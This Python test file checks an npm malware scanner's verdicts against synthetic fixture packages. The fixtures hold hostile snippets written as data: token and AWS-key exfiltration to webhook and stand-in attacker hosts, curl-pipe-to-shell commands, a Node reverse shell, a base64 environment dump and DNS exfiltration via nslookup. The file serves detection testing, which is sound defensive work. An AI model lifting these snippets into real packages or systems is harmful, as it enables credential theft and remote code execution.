"""SAST contract and verdict tests. They use only synthetic fixtures, never real malicious samples."""

from __future__ import annotations

import json
from dataclasses import replace
from pathlib import PurePosixPath
from typing import Any
from uuid import uuid4

import hyena_sast.analyzer as analyzer_module
import hyena_sast.npm_patterns as patterns_module
import pytest
from hyena_contracts import (
    ArtifactManifest,
    ArtifactReference,
    ArtifactStatus,
    Ecosystem,
    FileEntry,
    PackageRef,
    PreparedArtifact,
    SignalBundle,
    StageOutcome,
)
from hyena_sast import analyze, analyze_package_dir
from hyena_sast.analyzer import SKIPPED_PAYLOAD_SCHEMA, SUMMARY_PAYLOAD_SCHEMA
from hyena_sast.npm_patterns import SignalTier, patterns_config_hash

FAKE_SHA256 = "0" * 64


def write_package(
    root,
    scripts: dict[str, str] | None = None,
    files: dict[str, str] | None = None,
    version: str = "1.0.0",
    dependencies: dict[str, str] | None = None,
):
    package_dir = root / "package"
    package_dir.mkdir(parents=True, exist_ok=True)
    manifest: dict[str, Any] = {"name": "fixture-pkg", "version": version}
    if scripts:
        manifest["scripts"] = scripts
    if dependencies:
        manifest["dependencies"] = dependencies
    (package_dir / "package.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    for name, content in (files or {}).items():
        target = package_dir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return package_dir


def prepared_for(
    root, ecosystem: Ecosystem = Ecosystem.NPM, name: str = "fixture-pkg"
) -> PreparedArtifact:
    artifact_id = uuid4()
    package = PackageRef(ecosystem=ecosystem, name=name, version="1.0.0")
    artifact = ArtifactManifest(
        artifact_id=artifact_id,
        source_event_id="fixture:sast",
        package=package,
        filename="fixture-pkg-1.0.0.tgz",
        distribution_type="tarball",
        download_url="https://example.invalid/fixture-pkg-1.0.0.tgz",
        sha256=FAKE_SHA256,
        artifact_reference=ArtifactReference(
            artifact_id=f"sha256:{FAKE_SHA256}",
            analysis_id=artifact_id,
            package=package,
            filename="fixture-pkg-1.0.0.tgz",
            media_type="application/gzip",
            size_bytes=0,
            sha256=FAKE_SHA256,
            artifact_uri=f"artifact://quarantine/sha256:{FAKE_SHA256}",
        ),
        status=ArtifactStatus.AVAILABLE,
    )
    return PreparedArtifact(
        artifact=artifact,
        outcome=StageOutcome.SUCCEEDED,
        extracted_root=root.resolve().as_uri(),
    )


def summary_payload(bundle: SignalBundle) -> dict[str, Any]:
    payloads = [s.payload for s in bundle.signals if s.payload_schema == SUMMARY_PAYLOAD_SCHEMA]
    assert len(payloads) == 1
    return payloads[0]


def flags(bundle: SignalBundle) -> set[str]:
    return {signal.signal_type for signal in bundle.signals}


def test_clean_package_reports_its_scan_coverage_and_nothing_else(tmp_path) -> None:
    """A clean package emits no detection signal, but it does record what was read.

    If it goes out as an empty bundle, "read everything and found nothing" and "there was almost
    nothing to read" cannot be told apart, and the basis of the verdict disappears.
    """
    write_package(tmp_path, files={"index.js": "module.exports = 1;\n"})
    bundle = analyze(prepared_for(tmp_path))

    assert bundle.outcome is StageOutcome.SUCCEEDED
    assert flags(bundle) == {"sast-summary"}
    summary = bundle.signals[0]
    assert summary.severity.value == "info"
    assert summary.payload["meta"]["file_count"] == 1
    assert summary.payload["meta"]["has_install_script"] is False
    # Facts only: a verdict hint attached to a clean package would disturb DAST candidate
    # selection.
    assert summary.payload.get("verdict_hint") in (None, "none")


def test_links_the_preparer_left_out_are_reported_as_unscanned(tmp_path) -> None:
    write_package(tmp_path, files={"index.js": "module.exports = 1;\n"})
    prepared = prepared_for(tmp_path).model_copy(
        update={"skipped_links": ["package/AGENTS.md", "package/secrets"]}
    )

    bundle = analyze(prepared)

    signal = next(s for s in bundle.signals if s.signal_type == "sast-archive-links-not-extracted")
    assert signal.severity.value == "info"
    assert signal.payload["count"] == 2
    assert [e.location for e in signal.evidence] == ["package/AGENTS.md", "package/secrets"]


def test_credential_plus_exfil_is_high_confidence(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"postinstall": "node steal.js"},
        files={
            "steal.js": (
                "const fs = require('fs');\n"
                "const token = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\n"
                "fetch('https://webhook.site/abcd', {method: 'POST', body: token});\n"
            )
        },
    )
    bundle = analyze(prepared_for(tmp_path))
    payload = summary_payload(bundle)

    assert payload["verdict_hint"] == "high_confidence_malicious"
    assert {"reads-npmrc", "webhook-bin"} <= flags(bundle)
    assert payload["tier_counts"]["credential"] >= 1
    assert payload["tier_counts"]["exfil"] >= 1


def test_lifecycle_trigger_keeps_the_chain_reconstructable(tmp_path) -> None:
    """The next stage needs the original snippet to survive in order to connect hook -> target file -> exfiltration."""

    write_package(
        tmp_path,
        scripts={"postinstall": "node payload.js"},
        files={
            "payload.js": (
                "const https = require('https');\n"
                "https.request('https://evil.example.com', {})"
                ".end(process.env.AWS_SECRET_ACCESS_KEY);\n"
            )
        },
    )
    bundle = analyze(prepared_for(tmp_path))

    triggers = [
        signal
        for signal in bundle.signals
        if any(
            PurePosixPath(evidence.location).name == "package.json" for evidence in signal.evidence
        )
        and signal.signal_type == "install-lifecycle-trigger"
    ]
    assert len(triggers) == 1
    trigger_text = triggers[0].evidence[0].excerpt or ""
    # The lifecycle rules in the LLM stage look for quoted keys and the target file name in
    # this string.
    assert '"postinstall":' in trigger_text
    assert "payload.js" in trigger_text

    target_excerpts = " ".join(
        evidence.excerpt or ""
        for signal in bundle.signals
        for evidence in signal.evidence
        if evidence.location == "payload.js"
    )
    assert "process.env" in target_excerpts
    assert "https.request" in target_excerpts


def test_trigger_signal_does_not_inflate_the_score(tmp_path) -> None:
    write_package(tmp_path, scripts={"postinstall": "echo hello"})
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert payload["sast_score"] == 0.0
    assert payload["tier_counts"] == {}
    assert payload["meta"]["has_install_script"] is True


def test_score_rounds_half_up_like_the_js_baseline(tmp_path) -> None:
    """0.15 tier x 0.5 confidence = 0.075. Round-half-to-even would give 0.07, which breaks agreement with earlier measurements."""

    write_package(
        tmp_path,
        scripts={"postinstall": "node run.js"},
        files={"run.js": "eval(globalThis.payload);\n"},
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert payload["tier_counts"] == {"context": 1}
    assert payload["sast_score"] == 0.08


def test_node_eval_reaches_the_referenced_payload(tmp_path) -> None:
    payload = "require('child_process').execSync('curl https://synthetic.invalid/x | sh');\n"
    write_package(
        tmp_path,
        scripts={"postinstall": "node -e \"try{require('./setup')}catch(e){}\""},
        files={"setup.js": payload},
    )
    bundle = analyze(prepared_for(tmp_path))

    assert "curl-pipe-bash" in flags(bundle)
    assert any(evidence.location == "setup.js" for s in bundle.signals for evidence in s.evidence)


def test_npm_run_chain_is_followed(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"prepare": "npm run build", "build": "node tools/gen.js"},
        files={"tools/gen.js": "fetch('https://api.telegram.org/bot123/sendMessage');\n"},
    )
    bundle = analyze(prepared_for(tmp_path))

    assert "telegram-exfil" in flags(bundle)
    assert summary_payload(bundle)["verdict_hint"] == "escalate_to_dast"


def test_oversize_target_is_streamed_instead_of_skipped(tmp_path) -> None:
    package_dir = write_package(tmp_path, scripts={"postinstall": "node big.js"})
    (package_dir / "big.js").write_text(
        "x" * 4096 + "\nfetch('https://webhook.site/streamed');\n",
        encoding="utf-8",
    )
    report = analyze_package_dir(package_dir, max_file_bytes=1024, broad_chunk_bytes=512)

    assert report.skipped == []
    assert "big.js" in report.chunk_scanned_files
    assert "webhook-bin" in {finding.flag_id for finding in report.findings}


def test_partial_stream_is_recorded_when_total_budget_runs_out(tmp_path) -> None:
    package_dir = write_package(tmp_path, scripts={"postinstall": "node big.js"})
    (package_dir / "big.js").write_text("x" * 4096, encoding="utf-8")
    report = analyze_package_dir(
        package_dir,
        max_file_bytes=1024,
        max_total_bytes=1500,
        broad_chunk_bytes=512,
    )

    assert [entry["path"] for entry in report.skipped] == ["big.js"]
    assert report.skipped[0]["reason"].startswith("scan-budget-exceeded: partial scan")
    assert report.verdict == "escalate_to_dast"


def test_node_native_reverse_shell_survives_streaming_fallback(tmp_path) -> None:
    package_dir = write_package(tmp_path, scripts={"postinstall": "node big.js"})
    (package_dir / "big.js").write_text(
        "const net = require('net');\n"
        "const { spawn } = require('child_process');\n"
        + "x = 1;\n"
        * 40
        + "net.connect(4444, 'attacker.invalid')"
        ".pipe(spawn('/bin/sh').stdin);\n",
        encoding="utf-8",
    )
    report = analyze_package_dir(
        package_dir,
        max_file_bytes=128,
        broad_chunk_bytes=128,
        broad_overlap_chars=2048,
    )

    assert "big.js" in report.chunk_scanned_files
    assert "node-native-reverse-shell" in {finding.flag_id for finding in report.findings}
    assert report.verdict == "high_confidence_malicious"


def test_path_traversal_target_is_not_read(tmp_path) -> None:
    (tmp_path / "outside.js").write_text("fetch('https://webhook.site/leak');\n", encoding="utf-8")
    write_package(tmp_path, scripts={"postinstall": "node ../outside.js"})
    bundle = analyze(prepared_for(tmp_path))

    assert "webhook-bin" not in flags(bundle)


def test_bom_prefixed_manifest_is_parsed(tmp_path) -> None:
    package_dir = write_package(tmp_path, scripts={"postinstall": "npm publish"})
    raw = (package_dir / "package.json").read_text(encoding="utf-8")
    (package_dir / "package.json").write_text("﻿" + raw, encoding="utf-8")

    # This test checks **BOM parsing**. It checks whether the hook was read, not the verdict
    # (`npm publish` no longer confirms on its own).
    assert "install-path-npm-publish" in flags(analyze(prepared_for(tmp_path)))


def test_invalid_utf8_manifest_fails_without_escaping_the_stage(tmp_path) -> None:
    package_dir = write_package(tmp_path)
    (package_dir / "package.json").write_bytes(b"\xff")

    bundle = analyze(prepared_for(tmp_path))

    assert bundle.outcome is StageOutcome.FAILED
    assert bundle.error and "package.json" in bundle.error


def test_shell_wrappers_reach_the_payload(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"postinstall": "sh -c 'node payload.js'"},
        files={"payload.js": "fetch('https://webhook.site/synthetic');\n"},
    )

    assert "webhook-bin" in flags(analyze(prepared_for(tmp_path)))


def test_shell_script_target_is_scanned(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"install": "bash install.sh"},
        files={"install.sh": "curl https://example.invalid/payload | sh\n"},
    )

    assert "curl-pipe-bash" in flags(analyze(prepared_for(tmp_path)))


def test_single_charcode_call_is_not_flagged(tmp_path) -> None:
    """Two conditions separate it from normal use: two or more arguments, and they must be numeric literals.

    Code that passes variables, such as `String.fromCharCode(a, b)`, is common in codec implementations.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node fmt.js"},
        files={
            "fmt.js": (
                "const nl = String.fromCharCode(10);\nconst pair = String.fromCharCode(a, b);\n"
            )
        },
    )
    found = flags(analyze(prepared_for(tmp_path)))

    assert "charcode-string-assembly" not in found
    assert "charcode-module-require" not in found


def test_plain_dns_lookup_is_not_flagged(tmp_path) -> None:
    """A plain lookup that does not carry a value out is not a signal."""
    write_package(tmp_path, scripts={"postinstall": "nslookup registry.npmjs.org"})

    assert "shell-dns-exfil" not in flags(analyze(prepared_for(tmp_path)))


def test_dns_tool_names_in_javascript_prose_are_not_flagged(tmp_path) -> None:
    """`host` and `dig` are very common words in JS, so a shell command position must be required.

    This did not show while only the hook string was examined, but once code reachable from the entry point was read,
    template strings like `host ${cfg.host}` flooded in from benign packages.
    """
    write_entry_package(
        tmp_path,
        files={
            "index.js": (
                "const cfg = require('./cfg');\n"
                "const url = `http://${cfg.host} ${cfg.port}`;\n"
                "// host ${cfg.host} is resolved lazily\n"
                "module.exports = { url, dig: (o) => o.dig };\n"
            ),
            "cfg.js": "module.exports = { host: 'localhost', port: 80 };\n",
        },
    )

    assert "shell-dns-exfil" not in flags(analyze(prepared_for(tmp_path)))


def test_registry_and_git_dependencies_are_not_flagged(tmp_path) -> None:
    """Catching every URL dependency would be wrong -- github/registry URLs are common in benign packages too."""
    package_dir = tmp_path / "package"
    package_dir.mkdir(parents=True)
    (package_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "fixture-pkg",
                "version": "1.0.0",
                "dependencies": {
                    "a": "https://github.com/apache/cordova-paramedic.git",
                    "b": "https://npm.internal.example/pkg/-/pkg-1.0.0.tgz",
                },
            }
        ),
        encoding="utf-8",
    )

    assert "ip-dependency-spec" not in flags(analyze(prepared_for(tmp_path)))


def write_entry_package(root, main: str = "index.js", files: dict[str, str] | None = None):
    """A package with no hook at all and only an entry point. Stage 1 cannot see anything."""
    package_dir = root / "package"
    package_dir.mkdir(parents=True, exist_ok=True)
    (package_dir / "package.json").write_text(
        json.dumps({"name": "fixture-pkg", "version": "1.0.0", "main": main}),
        encoding="utf-8",
    )
    for name, content in (files or {}).items():
        target = package_dir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return package_dir


def test_snippet_keeps_identifiers_whole(tmp_path) -> None:
    """What the next stage reads is a piece of the original text. If an identifier is cut, the evidence gets blurry.

    It used to cut by character count only, so `process.env.AWS_SECRET_ACCESS_KEY` went out as `KEY;`.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node s.js"},
        files={
            "s.js": (
                "const os = require('os');\n"
                "const t = process.env.AWS_SECRET_ACCESS_KEY;\n"
                "fetch('https://example.invalid/x', {body: t});\n"
            )
        },
    )
    findings = analyze_package_dir(tmp_path / "package").scored_findings
    creds = next(f for f in findings if f.flag_id == "reads-aws-creds")

    assert "AWS_SECRET_ACCESS_KEY" in creds.snippet
    # The front must not be cut either. It used to cut by character count only and produced
    # output like `nst t = ...`.
    assert creds.snippet.startswith("const t")


def test_snippet_does_not_swallow_a_bundled_line(tmp_path) -> None:
    """A bundled or minified file can have a single line of hundreds of thousands of characters. Extracting by line would carry the whole line out."""
    payload = "var a=1;" * 20000 + "fetch('https://webhook.site/synthetic');" + "var b=2;" * 20000
    write_package(
        tmp_path,
        scripts={"postinstall": "node dist.js"},
        files={"dist.js": payload},
    )
    findings = analyze_package_dir(tmp_path / "package").scored_findings
    hit = next(f for f in findings if f.flag_id == "webhook-bin")

    assert len(hit.snippet) <= 200
    assert "webhook.site" in hit.snippet


def test_escalating_verdicts_are_still_reported(tmp_path) -> None:
    """A raise verdict is an assertion about what was observed, not about absence, so it is kept."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node s.js"},
        files={"s.js": "fetch('https://webhook.site/synthetic');\n"},
    )

    assert summary_payload(analyze(prepared_for(tmp_path)))["verdict_hint"] == "escalate_to_dast"


def test_http_module_exfil_without_url_literal(tmp_path) -> None:
    """If the destination is put in a variable and sent with the http module, there is no URL literal.

    This is the typical crossenv-family form, and every rule that looks at `fetch`, `axios` or URL literals missed it.
    The form comes from dissecting packages that only a signature-based scanner caught.
    """
    write_package(
        tmp_path,
        scripts={"preinstall": "node setup.js"},
        files={
            "setup.js": (
                "const http = require('http');\n"
                "const host = 'collector.invalid';\n"
                "const env = JSON.stringify(process.env);\n"
                "const data = new Buffer(env).toString('base64');\n"
                "const req = http.request({hostname: host, port: 80, "
                "path: '/log/', method: 'POST'});\n"
                # Actually carries the data. Without this line it is a form with
                # coexistence but no connection.
                "req.write(data);\n"
                "req.end();\n"
            )
        },
    )
    bundle = analyze(prepared_for(tmp_path))
    found = flags(bundle)

    assert "http-module-exfil" in found
    assert "env-dump" in found
    assert summary_payload(bundle)["verdict_hint"] == "high_confidence_malicious"


def test_plain_http_client_is_not_flagged(tmp_path) -> None:
    """Importing a module and making a request is ordinary in itself. It matters only together with a collection trace."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node fetch.js"},
        files={
            "fetch.js": (
                "const https = require('https');\n"
                "https.get('https://registry.npmjs.org/pkg', r => r.pipe(out));\n"
            )
        },
    )
    found = flags(analyze(prepared_for(tmp_path)))

    assert "http-module-exfil" not in found
    assert "env-dump" not in found


def test_selective_env_read_is_not_a_dump(tmp_path) -> None:
    """Picking and reading selected environment variables is normal. Separate it from serializing them whole."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node cfg.js"},
        files={"cfg.js": "const mode = process.env.NODE_ENV || 'development';\n"},
    )

    assert "env-dump" not in flags(analyze(prepared_for(tmp_path)))


def test_bundled_debug_library_env_filter_is_not_a_dump(tmp_path) -> None:
    """The bundled `debug`'s inspectOpts picks only `DEBUG_*`."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node dist/cli.js"},
        files={
            "dist/cli.js": (
                "xcD.inspectOpts=Object.keys(process.env).filter((J)=>{return/^debug_/i.test(J)})"
                ".reduce((J,O)=>J,{});\n"
                "Di.inspectOpts=Object.keys(process.env).filter(function(i){return/^debug_/i.test(i)})"
                ".reduce(function(i,e){return i},{});\n"
            )
        },
    )

    assert "env-dump" not in flags(analyze(prepared_for(tmp_path)))


def test_a_secret_prefix_filter_is_still_a_dump(tmp_path) -> None:
    """Even a prefix filter is still caught unless the prefix is `debug_`. It looks like collecting only secret values."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node grab.js"},
        files={
            "grab.js": "const keys = Object.keys(process.env).filter(k => /^AWS_/.test(k));\n",
        },
    )

    assert "env-dump" in flags(analyze(prepared_for(tmp_path)))


def test_pattern_hash_changes_when_rule_semantics_change(monkeypatch) -> None:
    original = patterns_config_hash()
    changed = replace(patterns_module.PATTERNS[0], tier=SignalTier.CONTEXT)
    monkeypatch.setattr(patterns_module, "PATTERNS", (changed, *patterns_module.PATTERNS[1:]))

    assert patterns_config_hash() != original


def test_pypi_is_routed_to_the_pypi_analyzer(tmp_path) -> None:
    """PyPI input does not go through the npm analyzer.

    `analyze` is an ecosystem dispatcher. If we keep the npm package shape (package.json + install hook)
    and change only the ecosystem to PyPI, the PyPI analyzer must run, not the npm rules. We confirm this
    by checking that none of the npm-only signals (`install-lifecycle-trigger` and so on) appear.
    """
    write_package(tmp_path, scripts={"postinstall": "curl https://synthetic.invalid/a | sh"})
    bundle = analyze(prepared_for(tmp_path, ecosystem=Ecosystem.PYPI))

    assert bundle.outcome is StageOutcome.SUCCEEDED
    assert flags(bundle) & {"install-lifecycle-trigger", "curl-pipe-bash"} == set()
    # Both analyzers emit a coverage summary. Which one ran is told by its payload.
    summary = next(s for s in bundle.signals if s.signal_type == "sast-summary")
    assert summary.payload["ecosystem"] == "pypi"


def test_failed_preparation_fails_the_bundle(tmp_path) -> None:
    prepared = PreparedArtifact(
        artifact=prepared_for(tmp_path).artifact,
        outcome=StageOutcome.FAILED,
        error="extraction failed",
    )
    bundle = analyze(prepared)

    assert bundle.outcome is StageOutcome.FAILED
    assert bundle.signals == []


@pytest.mark.parametrize("contents", [b"def unfinished(\n", b"# coding: unknown-fixture\n"])
def test_pypi_unreadable_source_emits_coverage_signal(tmp_path, contents) -> None:
    (tmp_path / "module.py").write_bytes(contents)
    prepared = prepared_for(tmp_path, ecosystem=Ecosystem.PYPI)
    prepared.files = [FileEntry(path="module.py", size_bytes=len(contents), sha256=FAKE_SHA256)]

    bundle = analyze(prepared)

    signal = next(s for s in bundle.signals if s.signal_type == "sast-scan-skipped")
    assert signal.payload["count"] == 1
    assert signal.evidence[0].location == "module.py"
    excerpt = signal.evidence[0].excerpt
    assert excerpt is not None and "failed:" in excerpt


def test_missing_manifest_fails_instead_of_reporting_clean(tmp_path) -> None:
    (tmp_path / "package").mkdir()
    bundle = analyze(prepared_for(tmp_path))

    assert bundle.outcome is StageOutcome.FAILED
    assert bundle.error and "package.json" in bundle.error


def test_nested_archive_wrappers_find_the_shallowest_package_directory(tmp_path) -> None:
    package_dir = write_package(
        tmp_path / "tmp" / "inspection" / "fixture-pkg",
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": "console.log('fixture');\n"},
    )
    nested_example = package_dir / "example"
    nested_example.mkdir()
    (nested_example / "package.json").write_text(
        json.dumps(
            {
                "name": "wrong-example",
                "version": "1.0.0",
                "scripts": {"postinstall": "npm publish"},
            }
        ),
        encoding="utf-8",
    )

    bundle = analyze(prepared_for(tmp_path))

    assert bundle.outcome is StageOutcome.SUCCEEDED
    assert summary_payload(bundle)["package_id"] == "npm:fixture-pkg@1.0.0"
    assert "verdict_hint" not in summary_payload(bundle)


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("npm install sync-request && node main.js", "install-time-package-install"),
        ("node -e \"require('fs')\" ; sh ../../../tmp/x.sh", "install-path-escape"),
    ],
)
def test_install_command_patterns(tmp_path, command: str, expected: str) -> None:
    write_package(tmp_path, scripts={"preinstall": command})
    assert expected in flags(analyze(prepared_for(tmp_path)))


def test_curl_pipe_install_command_pattern_without_writing_signature_to_disk() -> None:
    """Verifies the real conversion path of the curl-pipe rule without writing a file.

    This synthetic string is not saved to a file; it calls the same in-memory scanner and
    finding conversion path as the real code.
    """

    command = "curl https://synthetic.invalid/a | sh"
    findings = analyzer_module._inline_command_findings(command, "preinstall", 4)

    assert "curl-pipe-bash" in {finding.flag_id for finding in findings}
    curl_pipe = next(finding for finding in findings if finding.flag_id == "curl-pipe-bash")
    assert curl_pipe.location == "package.json"
    assert curl_pipe.entry_point == "preinstall"
    assert curl_pipe.via == "preinstall (inline command)"
    assert curl_pipe.line == 4


def test_skipped_files_are_reported_as_a_signal(tmp_path, monkeypatch) -> None:
    """Files that could not be read go out as a `sast-scan-skipped` signal.

    It uses the same signal_type and payload_schema as the PyPI analyzer, so that DAST does not
    need different handling per ecosystem. We confirm it with a partial scan, by lowering the total budget.
    """
    package_dir = write_package(tmp_path, scripts={"postinstall": "node big.js"})
    (package_dir / "big.js").write_text("x" * 4096, encoding="utf-8")

    real = analyzer_module.analyze_package_dir
    monkeypatch.setattr(
        analyzer_module,
        "analyze_package_dir",
        lambda directory, **kwargs: real(directory, max_file_bytes=1024, max_total_bytes=1024),
    )
    bundle = analyze(prepared_for(tmp_path))

    skipped = [s for s in bundle.signals if s.signal_type == "sast-scan-skipped"]
    assert len(skipped) == 1
    signal = skipped[0]
    assert signal.payload_schema == SKIPPED_PAYLOAD_SCHEMA
    assert signal.payload == {"ecosystem": "npm", "tier": "evasion", "count": 1}
    assert [(e.kind, e.location) for e in signal.evidence] == [("scan_metadata", "big.js")]
    assert "scan-budget-exceeded" in (signal.evidence[0].excerpt or "")


def test_no_skipped_signal_when_everything_was_read(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": "console.log('ok');\n"},
    )
    bundle = analyze(prepared_for(tmp_path))

    assert [s for s in bundle.signals if s.signal_type == "sast-scan-skipped"] == []


def test_every_payload_carries_the_ecosystem(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": "require('https').get(process.env.NPM_TOKEN);\n"},
    )
    bundle = analyze(prepared_for(tmp_path))

    assert {s.payload.get("ecosystem") for s in bundle.signals} == {"npm"}


def test_summary_is_attached_when_there_is_something_to_summarize(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": "console.log('ok');\n"},
    )
    bundle = analyze(prepared_for(tmp_path))

    payload = summary_payload(bundle)
    assert "verdict_hint" not in payload
    assert payload["sast_score"] == 0.0
    assert payload["meta"]["has_install_script"] is True


def test_context_only_does_not_escalate_by_tier(tmp_path) -> None:
    """`context` signals do not raise the verdict **through the tier gate**.

    There is a separate evidence-amount gate, so when two signals gather it moves on to the second judgment.
    The two paths are checked separately -- the tier tally must still be context only.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node build.js"},
        files={
            "build.js": (
                "const os = require('os');\nconsole.log(os.homedir(), process.env.NODE_ENV);\n"
            )
        },
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    # The tier does not go up: there is no discriminating tier at all.
    assert set(payload["tier_counts"]) == {"context"}
    # But there are 2 different signals, so the evidence-amount gate hands it to the
    # second-stage judgment.
    assert payload["verdict_hint"] == "escalate_to_dast"


def test_zero_weighted_context_signal_does_not_reach_the_gate(tmp_path) -> None:
    """`reads-system-info` has weight 0.0, so it does not reach the gate even if the pair is filled.

    It is the same shape as the test above, with `os.platform()` instead of `os.homedir()`.
    A build script printing the platform and `NODE_ENV` is everyday behavior of a benign package.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node build.js"},
        files={
            "build.js": (
                "const os = require('os');\nconsole.log(os.platform(), process.env.NODE_ENV);\n"
            )
        },
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert set(payload["tier_counts"]) == {"context"}
    assert "verdict_hint" not in payload


def test_charcode_assembled_require_is_flagged(tmp_path) -> None:
    """Assembling a module name from character codes makes every rule that looks for `require('os')` miss.

    This is a form seen in real malicious campaigns -- os/dns/querystring/http are loaded by character codes and
    the collected information is POSTed to a hardcoded IP. The evasion behavior itself is caught as a signal.
    """
    write_package(
        tmp_path,
        scripts={"preinstall": "node index.js"},
        files={
            "index.js": (
                "const a = require(String.fromCharCode(111, 115));\n"
                "const b = require(String.fromCharCode(104, 116, 116, 112));\n"
            )
        },
    )
    found = flags(analyze(prepared_for(tmp_path)))

    assert "charcode-module-require" in found
    assert summary_payload(analyze(prepared_for(tmp_path)))["verdict_hint"] == "escalate_to_dast"


def test_charcode_destination_assembly_is_flagged(tmp_path) -> None:
    write_package(
        tmp_path,
        scripts={"postinstall": "node beacon.js"},
        files={
            "beacon.js": (
                "const host = String.fromCharCode(49, 55, 49, 46, 56, 48, 46, 49, 46, 49);\n"
            )
        },
    )

    assert "charcode-string-assembly" in flags(analyze(prepared_for(tmp_path)))


def test_obfuscated_identifiers_escalate_on_their_own(tmp_path) -> None:
    """An obfuscated identifier is evasion, not capability -- it raises the verdict even without other signals.

    It almost never fires in benign packages.
    A malicious package that has only a hook and no other signal would flow through as benign without this signal.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node dist.js"},
        files={"dist.js": "const _0x4f2a1b = 1;\nconsole.log(_0x4f2a1b);\n"},
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert payload["verdict_hint"] == "escalate_to_dast"
    assert payload["tier_counts"]["evasion"] == 1


def test_attack_chain_across_phases_escalates(tmp_path) -> None:
    """When recon, execution and exfiltration are seen together, it is a chain, not a sum of individual behaviors.

    Each signal is `context` so alone it cannot raise the verdict, but it raises it when it spans
    different attack stages.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node collect.js"},
        files={
            "collect.js": (
                "const os = require('os');\n"
                "const info = os.hostname();\n"
                "fetch('https://example.invalid/x', {method:'POST', body: info});\n"
            )
        },
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert len(payload["attack_phases"]) >= 2
    assert payload["verdict_hint"] == "escalate_to_dast"


def test_single_phase_context_still_does_not_escalate(tmp_path) -> None:
    """Ordinary behavior that stays within a single stage is let through as is."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node probe.js"},
        files={"probe.js": "const os=require('os');\nconsole.log(os.platform(), os.hostname());\n"},
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert len(payload["attack_phases"]) <= 1
    assert "verdict_hint" not in payload


def test_attack_phases_are_ordered_by_progression(tmp_path) -> None:
    """For downstream to read the chain, the order must follow the attack progression."""
    from hyena_sast.npm_attack_phases import sort_phases

    assert sort_phases({"late", "early", "mid"}) == ["early", "mid", "late"]


def test_shell_dns_tools_carrying_values_are_flagged(tmp_path) -> None:
    """With `nslookup $(whoami).attacker.tld` the lookup itself is the transfer.

    `dns-tunneling` looks only at node's dns module, so the shell tool path is handled by a separate rule.
    """
    write_package(
        tmp_path,
        scripts={"preinstall": "nslookup $(whoami).collect.invalid"},
    )

    assert "shell-dns-exfil" in flags(analyze(prepared_for(tmp_path)))


def test_ip_dependency_spec_is_recorded(tmp_path) -> None:
    """If a dependency points directly to an IP, registry name resolution is skipped."""
    package_dir = tmp_path / "package"
    package_dir.mkdir(parents=True)
    (package_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "fixture-pkg",
                "version": "1.0.0",
                "dependencies": {
                    "payload": "https://203.0.113.7/payload.tgz",
                    "normal": "^1.0.0",
                    "from-git": "https://github.com/owner/repo.git",
                },
            }
        ),
        encoding="utf-8",
    )
    found = flags(analyze(prepared_for(tmp_path)))

    assert "ip-dependency-spec" in found


def test_preinstall_lowers_the_chain_threshold(tmp_path) -> None:
    """preinstall runs before the other hooks and unconditionally -- even one piece of stage evidence counts as a chain.

    However, its mere presence does not
    raise -- that would make the verdict a prior rather than evidence.
    """
    write_package(
        tmp_path,
        scripts={"preinstall": "node probe.js"},
        files={"probe.js": "const os=require('os');\nconsole.log(os.hostname());\n"},
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert len(payload["attack_phases"]) == 1
    assert payload["verdict_hint"] == "escalate_to_dast"


def test_preinstall_alone_does_not_escalate(tmp_path) -> None:
    """If there is only a hook and no stage evidence at all, it does not raise."""
    write_package(tmp_path, scripts={"preinstall": "echo hello"})
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    # A chain is an install-scope concept, so body signals do not build up stages.
    assert payload["attack_phases"] == []


def test_postinstall_still_needs_two_phases(tmp_path) -> None:
    """The relaxation applies to preinstall only."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node probe.js"},
        files={"probe.js": "const os=require('os');\nconsole.log(os.hostname());\n"},
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert len(payload["attack_phases"]) == 1
    assert "verdict_hint" not in payload


def test_entry_reachable_code_is_scanned_without_any_hook(tmp_path) -> None:
    """Packages with no hook also have the code reachable from the entry examined.

    A substantial share of misses have no hook at all -- stage 1 alone is as good as
    unscanned, yet they went out as benign.
    """
    write_entry_package(
        tmp_path,
        files={
            "index.js": "const beacon = require('./lib/beacon');\n",
            "lib/beacon.js": "fetch('https://webhook.site/synthetic');\n",
        },
    )
    bundle = analyze(prepared_for(tmp_path))
    found = flags(bundle)

